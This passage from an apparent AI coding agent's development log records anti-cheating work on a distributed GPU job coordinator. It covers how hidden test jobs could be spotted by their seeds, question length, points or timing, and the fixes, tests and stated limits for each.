- I broke the new code 16 ways on purpose (hold always off, one fixed wait, wait not stored, deadline counted from sending, the private event made public, a public "created" while waiting, tests not allowed to wait, held aimed tests reported as stuck, late-release warning dropped, window measured from sending, settings warning skipping held tests, re-check count including tests, default off, bad settings allowed, wait misreported, setting name not registered). **All 16 were caught** (the window one only after I added a second, normal-looking test to the warning check).
- **Full suite: 2,895 tests, 2,894 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** this stops a batch from looking like a batch; it doesn't make tests arrive at the same moments as normal work. If normal work only ever comes in big bursts, a lone job between bursts is still a hint. Tests now reach rigs 1-10 minutes after you send them. No change to the ledger layout. Nothing ran on a GPU.

**What you learned**
1. **"When" is data too.** A job's creation time is public, so the pattern of arrivals can give away who sent it, even when everything else about the job looks normal.
2. **Batches stand out.** Ten jobs in one second look nothing like jobs trickling in. Sending them one at a time with random gaps hides the batch.
3. **Reuse a fix that already works.** Re-checks had the same problem in 0.5.71 and got a "hold, then release at a random time" fix. Hidden tests now use the same machinery instead of a new one, so there's less new code to get wrong.
4. **A test that passes on old code can still be useful.** The replay with the hold switched off *must* still leak; if it ever stopped leaking, the "after" result would prove nothing.


## 2026-11-29 (UTC): Hidden tests' numbers picked from another range (0.5.89)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-seventh "code audit" pass, picking up a limit that 0.5.87 wrote down: **a hidden test whose seed comes from a different range than normal work's.**

**Found (old tree, in-process coordinator)**
1. **The older warning only knows "few values".** Since 0.5.87, operator health warns when a test uses a setting value normal work never uses, but only if normal work sticks to a few values (seed always 0, say). If every normal job picks its own random seed, every seed is "new", so it says nothing.
2. **But a range still shows.** Normal work picked seeds from 1-1000; the tests picked theirs from 5000-5999.
3. **So the biggest gap picked them out.** Replay: 30 normal jobs, 10 hidden tests, one rig doing everything. A rig that sorted the seeds it saw, cut the list at the biggest jump and called the smaller side "test" was **right 40 times out of 40**: all 10 tests spotted, no normal job wrongly flagged. Operator health: no warning.

**Shipped (`test-range-v1`)**
- **A second warning, for spread-out settings.** Operator health now also warns when an open hidden test's seed, answer length or timeout lies **well outside** the range the newest 200 normal jobs of the same type use. "Well outside" means more than 3 average gaps past the lowest or highest normal value, and it only checks once there are at least 20 normal jobs to compare.
- It covers exactly the settings the older warning skips, so one cause never gives two warnings. Held tests count; finished ones don't.
- New `hidden_test_ranges` numbers on the operator health page. The warning names the setting (e.g. `seed`), never the value or which test.

**Proof**
- The same replay after the fix: the warning counts all 10 tests and names `seed` only.
- **How often it cries wolf:** a test value drawn exactly the way normal work draws it is flagged about 0.6% of the time with 20 normal jobs, 0.07% with 200. A test from the next range up (1500-2500 against normal 1-1000) is caught more than 95% of the time even with only 20.
- 12 new tests in `tests/test_test_range.py`, **10 fail on the old code** (the other 2: the leak replay, which must still leak, and a case where the older warning is the right one).
- I broke the new code 14 ways on purpose (no "spread out" check, wrong minimum, only the top end checked, no margin, `<=` instead of `<`, margin too wide, minimum too small, finished tests counted, held tests skipped, tests counted as normal work, names cut short, warning dropped, names printed as a list, oldest work used instead of newest). **All 14 were caught.**
- **Full suite: 2,907 tests, 2,906 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** this is a warning, not a fix: the coordinator can't change a test's seed without changing its right answer, so you still pick the values. A value *inside* normal work's range, but where normal work never puts one (normal seeds all even, test seeds odd), isn't caught; neither is the question's own wording, language or length. No change to the ledger layout, no new setting. Nothing ran on a GPU.

**What you learned**
1. **"New" isn't the same as "odd".** When every normal job has a random seed, every seed is new, so "never seen before" is useless. What gives a test away is being *far from* everything else.
2. **Gaps are a ruler.** The average gap between normal values tells you how close together they sit. A value a few gaps past the edge is plausible; a value thousands of gaps away is not.
3. **Every alarm has a false-alarm rate.** Any rule like this will sometimes flag an innocent value. Measuring that rate (0.6% here) and choosing the margin on purpose beats guessing.
4. **Split the work between rules.** The older warning handles "few values", the new one handles "spread out", so a single cause never shows up twice.

## 2026-11-29 (UTC): Hidden tests' questions much longer than normal work's (0.5.90)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-eighth "code audit" pass, picking up a limit that both 0.5.87 and 0.5.89 wrote down: **does the question's *length* give a hidden test away?**

**Found (old tree, in-process coordinator)**
1. **The question reaches the rig as typed.** Since 0.5.87 the coordinator rewrites a job's *settings* into one standard form, but it keeps the question character for character (changing it would change the job). The settings warnings look at seed, answer length, timeout and model, not the question.
2. **Normal questions and test questions tend to differ in length.** Submitters send short one-liners ("Name a boat"); a hand-written test pool easily runs to a paragraph.
3. **So the biggest gap picked them out.** Replay: 30 normal jobs with one-line questions of 20-90 characters, 10 hidden tests of 300-600 characters, every setting alike, one rig doing everything. A rig that sorted the question lengths it saw, cut at the biggest jump and called the smaller side "test" was **right 40 times out of 40**: all 10 tests spotted, no normal job wrongly flagged. Operator health: no warning.

**Shipped (`test-length-v1`)**
- **A third warning, for the question itself.** Operator health now warns when an open hidden test's question length (characters) or number of lines lies **well outside** what the newest 200 normal jobs of the same type use: more than 3 average gaps past the shortest or longest, once there are at least 20 normal jobs.
- **Measured between different lengths.** Lengths repeat a lot (200 questions of 20-90 characters use each length about three times). Counting the repeats would make the range look tighter than it is, and a 91-character test would look odd; it doesn't.
- **One value is the tightest range.** If every normal question is on one line, a test on four lines stands out, and is named `prompt_lines`.
- New `hidden_test_lengths` numbers on the operator health page. The warning names the measure (`prompt_chars` or `prompt_lines`), never the length or which test. Held tests count; finished ones and SHA-256 practice jobs don't.

**Proof**
- The same replay after the fix: the warning counts all 10 tests and names `prompt_chars` only.
- **How often it cries wolf:** real question lengths have a long tail (most short, a few long). Drawn that way, a test written like normal work is flagged about **3%** of the time with 20 normal jobs, **0.5%** with 200. A wider margin barely helps (5 gaps: 2.3% and 0.4%), because most false alarms are simply a question longer than any normal one seen yet, so I kept the same margin as last hour's warning. It gets quieter as normal work piles up. A paragraph-long test among one-liners is caught 90-98% of the time; 600+ characters, over 99.9%.
- 14 new tests in `tests/test_test_length.py`, **13 fail on the old code** (the other one is the leak replay, which must still leak). One of my own tests had a counting slip ("for a gull" is 10 characters, not 9); fixed the test, not the code.
- I broke the new code 16 ways on purpose (rule always quiet, no minimum, repeats counted in the gap, only the top end checked, one-value case ignored, no margin, `<=` instead of `<`, line count dropped, bytes counted instead of characters, held tests skipped, finished tests counted, oldest work used instead of newest, tests counted as normal work, warning dropped, names printed as a list, names cut short). **All 16 were caught.**
- **Full suite: 2,921 tests, 2,920 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** this is a warning, not a fix: the coordinator can't shorten your question without changing the job, so you still write tests to match. A length *inside* normal work's range isn't checked, and neither is the wording, language or topic (tests all about boats among normal work about cooking is still a hint). No change to the ledger layout, no new setting. Nothing ran on a GPU.

**What you learned**
1. **What you can't rewrite, you have to match.** The coordinator could fix the format and the timing for you; it can't fix the question. A warning that says *which* thing stands out is the next best help.
2. **Repeats can fool a ruler.** If you measure "how close together are normal values" by counting every job, lots of repeats make the spacing look tiny. Measuring between the *different* values gives an honest spacing.
3. **Some false alarms are unavoidable.** With long-tailed data, any new question has roughly a 1-in-(jobs seen + 1) chance of being the longest yet. No margin removes that; more normal work does.
4. **Keep one rule per cause.** A long test warns here; an odd seed warns in the range warning; the same test never shows up twice for one reason.

## 2026-11-29 (UTC): Hidden tests checked before they're sent, not after (0.5.91)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-ninth "code audit" pass. The last three hours added three warnings about hidden tests that stand out from normal work. This hour asked: **when do those warnings fire?**

**Found (old tree, in-process coordinator)**
1. **Only after the test is on offer.** All three warnings (odd setting, number from another range, question much longer) look at tests that are already queued. By the time operator health warns, any rig can already take the test and spot it.
2. **The pool tool never asked.** `challenge_pool issue` sent whatever it drew from your pool.
3. **Replay:** 30 one-line normal questions of 20-90 characters, one 450-character test in the pool. `issue --count 1` queued it (1 open test), and only then did health warn. Too late.

**Shipped (`blend-check-v1`)**
- **One profile, two uses.** The three checks now share one description of the newest 200 normal jobs, so the warning and the new check can't drift apart.
- **Check first.** `POST /v1/challenges` takes `blend_check: true`. The coordinator runs the same three checks on the test *before* queuing it. If any fires: `409`, nothing queued, and the message names what stands out (`prompt_chars`, `seed`, ...), never values or the question. Off by default on the API, so older scripts keep working.
- **The pool tool asks by default.** `challenge_pool issue` and `issue-leads` send it (`--no-blend-check` to skip). A refused test **stays in your pool** (not used up), is listed with the reason, and the next one is tried, up to 20 per run. If nothing blends in, it tells you to add tests that look like normal work or wait for more normal work. If a coordinator accepts tests without confirming it checked them, the tool says so.

**Proof**
- The same replay after the fix: 0 tests queued, the long one still in the pool, no warning needed.
- **The check and the warnings always agree:** for 60 random tests (mixed lengths, lines, seeds, `max_tokens`), the check refused exactly the ones health flags once queued.
- 19 new tests in `tests/test_blend_check.py`, **15 fail on the old code** (the other 4 check what must not change: wrong answers are still refused first, the operator token is still needed, too little normal work still lets a test through, the leads tool passes `--no-blend-check` on).
- I broke the new code 16 ways on purpose (check always passes, each of the three checks left out in turn, field never sent, refused test not put back, refused test counted as used, no 20-refusal cap, older coordinator not reported, wrong reason for a skipped lead, on by default on the API, off by default in the tool, leads not counting refusals, reply always saying "checked", command-line flag ignored, leads ignoring the flag). **All 16 were caught** (the last one only after I added a test for it).
- **Full suite: 2,940 tests, 2,939 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** the check is only as good as the three warnings: under 20 normal jobs of a type it can't tell, and a question's wording, language and topic still aren't checked. Normal work keeps changing after a test is queued, so the health warnings stay. No change to the ledger layout, no new setting. Nothing ran on a GPU.

**What you learned**
1. **A warning after the fact is a smoke alarm, not a lock.** It tells you something already went wrong. Checking *before* the test goes out stops the leak instead of reporting it.
2. **One rule, one place.** The warning and the check use the same code, so they can't disagree. If they had separate copies, one would eventually be fixed and the other forgotten.
3. **"No" shouldn't cost you a test.** A test refused for standing out wasn't seen by anyone, so it goes back in the pool. A test that may have been sent is crossed off for good; that rule hasn't changed.
4. **Old and new versions should notice each other.** An older coordinator ignores the new field silently, so the reply now says "checked", and the tool reports when that's missing.

## 2026-12-04 (UTC): Hidden tests gave themselves away by their points (0.5.92)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the fortieth "code audit" pass. The last six passes made hidden tests look like normal work in every way a rig can measure (deadline, text form, settings, number ranges, question length, arrival time). This hour asked: **what else is in the signed job a rig gets before it runs anything?** Answer: its points.

**Found (old tree, in-process coordinator, real `challenge_pool` code)**
1. **Points are in every signed job.** A rig sees `reward_points` the moment it takes a job.
2. **No table, no match.** `POINTS_TABLE` fixes one number per job type, but it's off by default (it's on your decision list). Without it, whoever queues a job picks its points, and your private pool tool never sends any, so **every hidden test paid the default 1 point**. The code even had a comment saying tests get "the same points as normal work"; that was only true with a table.
3. **Replay:** 30 normal jobs at 10 points, 10 tests from the pool mixed in, one rig doing everything. Tests paid 1, work paid 10. A rig calling "test" whenever a job paid an unusual number was **right 40 of 40** (10 of 10 tests, no false alarm). No warning fired, and last session's "check before sending" didn't look at points.

**Shipped (`test-points-v1`)**
- **Copy, don't guess.** With no table, a test sent without points now copies them from a random one of the newest 200 normal jobs of the same type (the same trick the deadline uses since 0.5.86). Common numbers come up as often as normal work pays them. Other tests and re-checks are never copied, so tests can't drift off together.
- **The operator's own number still works,** and a table still decides when it's set. The reply says where the number came from (`copied-from-normal-work`, `as-asked`, `points-table`, `default-no-normal-work`).
- **Health warns** (`hidden_test_points`) when an open test pays a number no recent normal job of its type pays, without naming the number or the test. **The blend check refuses** such a test before it's queued (`by: reward_points`).

**Proof**
- The same replay after the fix: every job the rig saw paid 10, tests included; no warning.
- 15 new tests in `tests/test_test_points.py`, **all 15 fail on the old code**.
- I broke the new code 14 ways on purpose (copying off, always the newest job, your number ignored, table bypassed, blend check not told the points, warning off, table ignored, tests and re-checks copied, oldest jobs copied, finished tests counted, types with no work counted, blend check ignoring points two ways, other job types copied). **All 14 were caught.**
- One older test failed after the change. It wasn't a bug in the new code: it relied on the order of random numbers, and a normal job's 60 s lease could run out during a test's 60-600 s hold. It now finishes that job first.
- **Full suite on the committed tree:** see the line below this entry.

**Honest limits:** a test sent before any normal work of its type pays the default 1 (health already warns that every job of such a type is a test). Normal work's points can change after a test is queued, so the warning stays. Setting `POINTS_TABLE` is still the cleaner fix and also stops a submitter from picking points. No ledger layout change, no new setting. Nothing ran on a GPU.

**What you learned**
1. **Everything in the envelope is a clue.** A cheater doesn't need to read the question; any field that differs between tests and real work (deadline, points, spacing) is enough.
2. **Copying beats choosing.** Picking a "normal-looking" number by hand is a guess; copying one from real recent work matches it by construction, including how often each number shows up.
3. **Defaults leak.** Nobody chose "tests pay 1 point". It happened because one tool left the field out and the server filled in its default. Look at what a default *says* about who sent the request.
4. **Comments aren't proof.** The code said "same points as normal work" and was right only in one setup. A test is what turned the comment into a fact.
- **Full suite on the committed tree (cc26915): 2,955 tests, 2,954 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): One person's cards could spot re-checks by being passed over (0.5.93)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the forty-first "code audit" pass. The last seven passes made hidden tests look like normal work *inside the job* (deadline, text, settings, numbers, length, timing, points). This hour asked: **what can a rig learn from how a job is handed out?**

**Found (old tree, in-process coordinator)**
1. **Normal work goes to whoever asks first.** Re-checks and aimed tests don't: each waits for the one rig it was handed to, and any other rig asking meanwhile gets "no queued jobs" or a newer job.
2. **The public page shows when a job was made.** So a person with two cards (like your two RX 470s) can compare notes afterwards: "card B asked *after* this job existed and got nothing, then card A got it." That never happens to normal work.
3. **Replay** (four rigs, two of them one person's; normal work every 5-40 s; rigs busy 5-50 s; idle rigs ask every 5 s):
   - tests aimed at one of the two cards by name: flagged **14 of 39** and **14 of 35**;
   - tests aimed at the `new` tier: **3 of 8** and **2 of 13**;
   - normal work: **0 of about 550**. When the tell fires, it is never wrong.

**Things I tried and threw away (worth knowing)**
- *Make the job public only when its rig asks.* Then every reserved job is made and taken in the same second, which normal work rarely is. Worse: "not same-second" would prove a job is *not* a test, so a cheater could cheat safely on most work.
- *Back-date the job's start.* The ledger-clock rule (0.5.65) forbids writing a time earlier than one already written, and `ledger_copy compare` would read it as you back-dating a job.

**Shipped (`sibling-share-v1`)**
- **Share within one owner.** When a rig asks and a job waiting for another rig *of the same owner* is next in line for it, and the asking rig is eligible by the same rule that made the first pick (not excluded, same `trusted-first` pool, same aimed tier), it takes the job, just as it would take normal work.
- **Nothing else moves.** The random pick already chose that owner, so their chance of getting each job is unchanged and polling faster still wins nothing. Older work still comes first; newer work never jumps ahead.
- **Bookkeeping.** A private event records `sibling-share-v1 from=<first pick>`. Audit follow-through gets a `shared` count, so the first pick isn't blamed for a job its owner did.
- **Named aims stay put.** A test you aim at one rig by name still waits for that rig (you chose it). The reply now says how many other active rigs that owner runs, and `challenge_pool issue` prints a warning when it's more than zero.

**Proof**
- The same tier-aimed replay after the fix: **0 of 10** and **0 of 13**; normal work still 0.
- 13 new tests in `tests/test_sibling_share.py`, **8 fail on the old code** (the other 5 check what must not change: another owner's rig still can't take it, your own work's re-check never reaches you, older work first, a struck card can't stand in under `trusted-first`, a card outside the aimed tier can't).
- I broke the new code 13 ways on purpose. **12 were caught.** The miss was deleting the "never share a named aim" line, which changes nothing because a named aim lists only that rig as eligible anyway (a second lock on the same door).
- **Full suite on the working tree: 2,966 passing, 2 skipped** (the root-only test, and the release test that only runs on a clean tree); see the line below for the committed tree.

**Honest limits:** rigs of *different* owners who compare notes can still see it (a ring under several names). A card outside the aimed tier or the `trusted-first` pool is still passed over (it showed up in the replay once a card passed 5 checks and left `new`). Aiming at a *person* instead of one rig would fix named aims, but older code would crash on the new kind of target, so it needs a ledger format change: it's the next item in TASKS. No ledger layout change, no new setting. Nothing ran on a GPU.

**What you learned**
1. **Silence is information.** A "nothing for you" answer tells a rig something when it can later see that there *was* something. What a system refuses to give can leak as much as what it gives.
2. **A fix can create a tell in the other direction.** The first idea made reserved jobs look odd in a new way, and that oddness would have told cheaters which jobs were *safe* to fake. Always ask what the fix makes visible, not only what it hides.
3. **Your own two cards are the realistic case.** You don't need a criminal ring to compare notes; one person with two rigs on one desk already can. Design for the setup you actually have.
4. **Share inside the boundary you already trust.** Same-owner rigs were already treated as one person for re-checks. Letting them share a waiting job changes nobody's odds, so it closes the leak at no cost.
- **Full suite on the committed tree (e72d1fd): 2,968 tests, 2,967 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): Aim a hidden test at a person, not one card (0.5.94)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour ended with one honest limit: a hidden test aimed at **one card by name** still lets that person's *other* card see itself passed over. It was written down as the next TASKS item, so this hour built it.

**The problem, in one line.** You aim a test at card A. Card B (same person) asks for work, gets nothing, and later sees on the public page that a job already existed. Normal work never does that, so B knows it was a test. The replay from last session still shows it when aimed by name (kept as a test so the limit stays known).

**Shipped (`owner-aim-v1`)**
- **A new kind of aim: the person.** `target_owner: "pat"` on `POST /v1/challenges`, or `python -m app.challenge_pool issue --owner pat`. One of pat's active cards is picked at random, and any of pat's other eligible cards may take it instead (the same sharing re-checks got last session). So none of pat's cards is ever passed over. Replay aimed at the person: **0 spotted** on both seeds; normal work still 0.
- **Helpful refusals.** No rig with that label: `404`, and if you typed `bob_smith` for `bob-smith` it says "did you mean 'bob-smith'?". All of that person's rigs revoked: `409`. Two kinds of aim at once: `422`.
- **The pick doesn't hog it.** Like a tier aim, the picked card has `AUDIT_ASSIGN_SECONDS` to show up; then another of the person's active cards is picked. A named aim still waits for its one card until the deadline.
- **The pool tool checks the coordinator listened.** A coordinator from before today doesn't know `target_owner` and would quietly send the test first-come. The tool now notices the reply doesn't echo the aim and says so.
- **The named-aim warning** now suggests `--owner`.
- **A new ledger check:** a test aimed at a person that ended up with another person's rig is flagged.

**Ledger format 3 (why the version number of the file went up)**
- No table changed, but a stored value now means something new (`owner:pat` in a job's target).
- I checked what yesterday's code does with it: on a ledger holding one owner-aimed test, the 0.5.93 code crashed with `bad target 'owner:pat'` when pat's other card asked for work, and for **every** rig once the first pick's turn ran out. One test would stop the whole network.
- So the format number is now 3, and the 0.5.93 code refuses to open the ledger (`LedgerTooNew`) instead of crashing mid-run. Opening an older ledger with today's code upgrades it in one recorded step (2 → 3).
- Shared ledger copies already remove every target, so a person's label in a target never gets published.

**Proof**
- 29 new tests in `tests/test_owner_aim.py`, **26 fail on the old code**. The 3 that pass there: the two replays aimed at the person (the old code ignores the new field and sends the test first-come, which can't be spotted this way either) and the named-aim replay that documents the remaining leak.
- I broke the new code 16 ways on purpose. **14 were caught at first.** The 2 misses got their own tests: matching owner labels with letter case (only labels written before 0.5.79 could show it) and a pick whose turn lasted to the deadline. Now **16 of 16**.
- Two older tests changed, on purpose: one listed `owner:x` as a target that must be refused (it's valid now), the other expected the pool's old "not both" wording.
- **Full suite on the working tree:** see the line below for the committed tree.

**Honest limits:** rigs of *different* owners comparing notes can still spot any reserved job (a ring under several names). A named aim is still allowed and still spottable by the owner's other cards (warned). The vouch-check follow-up (`issue-leads`) still aims at the lead card by name: added to TASKS. Code from 0.5.67 or older doesn't read the format number at all. Nothing ran on a GPU.

**What you learned**
1. **Aim at the thing you actually want to test.** You want to know if *a person* is honest; pinning the test to one of their cards made the test visible to their other card. Matching the target to the real question removed the leak.
2. **A new value can be as breaking as a new column.** No table changed, yet old code crashed on the new text. "Did the data's meaning change?" deserves a version bump just like "did the layout change?".
3. **Fail loudly at the door, not quietly in the middle.** Old code refusing to open the file is annoying; old code crashing on every rig's request mid-shift is an outage. The format number turns the second into the first.
4. **Old servers ignore what they don't understand.** An unknown field was silently dropped, which would have turned an aimed test into an unaimed one. When you send something new, check the reply echoes it back.
- **Full suite on the committed tree (7080ccc): 2,997 tests, 2,996 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): The vouch-check follow-up aims at the person, not one card (0.5.95)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour left one item on the list: `issue-leads`, the one-command follow-up to the vouch check, still aimed each test at the suspect card *by name*. So that card's sibling (same person, second card) could still see itself passed over and know a test was waiting.

**The problem, in one line.** The vouch check says "card B agreed with a card that was later caught, test it". The tool reserved a test for card B. If the same person also runs card B2, B2 asks for work, gets nothing, and later sees on the public page that a job already existed. That's the tell 0.5.93 and 0.5.94 closed everywhere else.

**Shipped (`lead-owner-v1`)**
- **The vouch check knows about the person.** Each lead now says how many other active cards its owner runs, how many hidden tests are already waiting for that *person*, and how to aim its test: at the owner when they run other cards, else at the card by name. A lead with a test waiting for its owner is no longer listed "to test", so running the command twice never sends that person a second test.
- **`issue-leads` aims at the person.** `target_owner` instead of `target_worker` when the vouch check says so. If two leads belong to one person, they get **one** test between them this run (the output says the second is covered by it). `--by-name` keeps the old behaviour, with a warning that the other cards can spot it.
- **Safe with an older coordinator.** A coordinator from before today doesn't count tests waiting for a person, so aiming at owners there would pile a new test onto the same person every run. The tool sees the missing `lead_aim` marker and aims by name there.
- **Careful with what the coordinator says.** An owner label that isn't a plain label (letters, digits, `. _ -`, up to 64) means "aim by name"; it's never sent or printed. A card count that isn't a sensible whole number stops the run before anything is sent. If the coordinator doesn't echo the aim back, the tool says so.
- **What didn't change:** a lead is only "checked" once *it* passes a test. If the person's other card takes the test, the lead stays on the list and the next run aims another at the person. No ledger format change, no points change, nothing automatic: you still run the command.

**Proof**
- 29 new tests in `tests/test_lead_owner.py`, **25 fail on the old code** (the ones that pass there check refusals and the by-name fallback, which the old tool met by never aiming at owners).
- Through the real app: the lead card can take the person-aimed test and pass it (cleared); the other card can take it instead (lead stays unchecked, next run aims again); two leads of one person get one test; a second run adds nothing; a dry run sends nothing; nothing printed contains a prompt or an answer.
- I broke the new code 13 ways on purpose. **12 were caught at first.** The miss: a *revoked* sibling card still counted as "another card", which would have aimed at a person with only one usable card. It got its own test (revoked and long-quiet siblings), now **13 of 13**.
- Lint (ruff) is clean on the files I touched.
- **Full suite:** see the line below.

**Honest limits:** rigs of *different* people comparing notes can still spot any reserved job (a ring under several names). Leads only exist once rigs run real AI jobs that get re-checked, so this has only run in software. Nothing ran on a GPU.

**What you learned**
1. **A fix has to reach every door.** 0.5.94 added "aim at the person" to the main tool, but the follow-up command still used the old door. After a fix, search for every other place that does the same thing.
2. **Counting what's waiting must match how you send.** Once tests can be aimed at a person, "does this card already have a test waiting?" has to count tests waiting for its owner too, or every run piles on another one.
3. **Don't let one test answer two questions.** A test passed by the person's *other* card says that card is honest, not the suspect one. So the suspect stays on the list until it passes one itself.
4. **When the other side is older, do the old safe thing.** If the coordinator can't count person-aimed tests, the tool quietly goes back to aiming by name rather than half-using a new feature.
- **Full suite on the committed tree (0a8c819): 3,026 tests, 3,025 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): A hidden test's answer belongs to one model file (0.5.96)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. So I went looking for a way the hidden tests could hurt an *honest* rig, and found one in how a test's known answer relates to the model file.

**The problem, in one line.** A hidden test's "right answer" is whatever the model file said when you made the test. If you later swap that file (`model_registry pin --replace`: a fresh download, another quantization), the old answers are wrong for the new file, but the tool kept sending them.

**Shown before the fix (old code, real pool tool and coordinator, in-process):** two tests made with file A; re-pin to file B; `challenge_pool issue` sent both; the coordinator signed them with B's hash; an honest rig running B gave B's answer; both tests failed. The rig got a strike, dropped to `suspect` (every result re-checked from then on), and operator health said "decide whether to revoke". With the optional penalty rule on, it would also lose that period's unchecked points. Nobody was warned.

**Shipped (`answer-model-v1`)**
- **Each test remembers its file.** `challenge_pool add` stores the sha256 of the model file pinned on this machine with every AI test (or the hash a line gives, which must be that same file). Practice SHA-256 tests run no model and store nothing.
- **Old answers stay home.** `issue` never sends a test made for another file (or for a model that isn't pinned any more). They stay in the pool, the output says how many, and pinning the old file back makes them usable again. `status` counts them. `issue-leads` only counts usable tests.
- **The coordinator double-checks.** The pool tool sends the hash; `POST /v1/challenges` refuses it with `409` (nothing queued) if the coordinator's own pin differs, and the tool then puts the test back and stops. A coordinator from before today ignores the hash; the tool notices and says so.
- **Operator health** counts open jobs (normal, re-checks, hidden tests) still carrying an old model hash after a re-pin, with a warning: rigs on the new file refuse them, and a re-check that expires leaves its original unchecked.
- **Older pool files:** AI tests added before today have no record, so they're kept back too; `python -m app.challenge_pool stamp-model --pool ...` records the pinned file for them if that's the file you made their answers with. (There are no real AI tests yet: the pool needs answers from the rig.)
- **What didn't change:** no ledger layout or format change, no points change, nothing new is sent to rigs.

**Proof**
- 25 new tests in `tests/test_answer_model.py`; **all 25 fail on the old code** (a few just because the new counts don't exist there; the repro, the coordinator refusal, the health counts and the hold-back fail on behaviour).
- One older test changed on purpose: it switched the model registry under both the pool tool and the coordinator to fake "the coordinator lacks the model". The pool tool now stops first; the coordinator's own `422` is still checked in that test.
- I broke the new code 14 ways on purpose; **14 of 14 caught**.
- Lint (ruff): no new findings in the files I touched.
- **Full suite on the working tree: 3,051 tests, 3,049 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree; see the line below).

**Honest limits:** the tool records which file the operator *says* made the answer; it can't see how an answer was produced. Re-checks of work done on the old file still can't run on the new one (now at least health says so). Nothing ran on a GPU.

**What you learned**
1. **A known answer is only "known" for one exact file.** Same model name, different file (re-download, other quantization) can mean different words. So the answer has to carry the file's fingerprint, not just the model's name.
2. **A check that fails honest people is worse than no check.** A strike on an honest rig erodes trust in the whole system. Guarding the tests themselves matters as much as guarding against cheaters.
3. **Check on both ends.** The pool's machine and the coordinator can have different registries; the pool checks locally, and the coordinator checks again before anything is queued.
4. **Changing a pin is an event with consequences.** Jobs already out there were made for the old file. Health now counts them so a re-pin isn't silent.
- **Full suite on the committed tree (2e55d6f): 3,051 tests, 3,050 passing, 1 skipped** (the root-only test, as designed).

## 2026-12-04 (UTC): Jobs made for an old model file are held back, not handed out (0.5.97)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it waits for your review), and `main` has nothing the drafts branch lacks. Every GPU item left needs the rig or a decision from you. Last hour's honest limit said re-checks made for an old model file "still expire after a re-pin". I followed that thread to see *how* they expire, and found they hurt honest rigs on the way.

**The problem, in one line.** After you swap the model file (`model_registry pin --replace`), the coordinator kept handing out jobs signed with the *old* file's hash. A rig already on the new file must refuse those, and a refused re-check counted as the rig **dropping** a check.

**Shown before the fix (old code, real coordinator and the real worker check, in-process):** rig A did an AI job; rig B was picked to re-check it; the model was re-pinned; B was handed the re-check, `demo_worker.check_manifest` refused it ("model pin mismatch"), the lease ran out, and B's audit follow-through read `dropped: 1`. That count is what operator health uses to warn about rigs that skip checks they don't like. The next pick would get the same job and the same mark. Old normal work did a smaller version: every rig took the oldest job first, refused it, and waited out the lease before newer work could move.

**Shipped (`stale-model-v1`)**
- **The coordinator checks its own pin before handing anything out.** Any queued job whose signed model hash isn't the file pinned on the coordinator now (or whose model isn't pinned any more) is **held back**: not handed out, nobody picked for it, newer work goes first.
- **Picks made before the re-pin are taken back** with a private `audit_assignment_withdrawn` / `test_assignment_withdrawn` event that never counts as a drop.
- **Nothing is thrown away.** Held jobs stay queued until their own deadline. Pin the old file back and they go out again. A re-check that runs out leaves its original `unaudited`, as before.
- **Every kind of job is held the same way** (normal work, re-checks, tie-breakers, hidden tests), so being held back tells a rig nothing about what a job was. Jobs with no model (`demo:sha256`) are untouched; a job already leased before the re-pin can still be sent back.
- **Health** now says `held_back_by: stale-model-v1`, and the warning says the old jobs are held back (no longer "rigs refuse them"). Health and the hold-back use one shared check (`tasks.stale_model_checker`), so they can't disagree.
- **New USER_TODO line:** if you ever swap the model file, pin the same file on every rig the same day.
- **What didn't change:** no ledger layout or format change, no points change, no new setting.

**Proof**
- 14 new tests in `tests/test_stale_model.py`, **9 fail on the old code**. The 5 that pass there check what must not change (the original ends `unaudited`; pinning back lets the re-check run and pass; a job leased before the re-pin still lands; no-model jobs; the same owner's other card doesn't take a held re-check, which the old code met by handing it to the first card instead).
- Two older tests changed on purpose: one claimed a re-check made after a re-pin (it now reads it from the ledger and checks the claim gets nothing), and the health counts gained `held_back_by`.
- I broke the new code 12 ways on purpose; **12 of 12 caught**.
- Lint (ruff): no new findings in the files I touched.
- **Full suite on the working tree: 3,065 tests, 3,063 passing, 2 skipped** (the root-only test, as designed, and a release test that only runs on a committed tree; see the line below).

**Honest limits:** the coordinator only knows *its own* pin. A rig that hasn't moved to the new file yet still gets new-file jobs it must refuse, and a re-check it refuses still counts as a drop, so move every rig soon after a re-pin. A broken registry file on the coordinator holds back every AI job until fixed (health shows the count). Nothing ran on a GPU.

**What you learned**
1. **Follow an "honest limit" to the end.** "These jobs just expire" sounded harmless; tracing what happens on the way to expiring showed honest rigs getting marked.
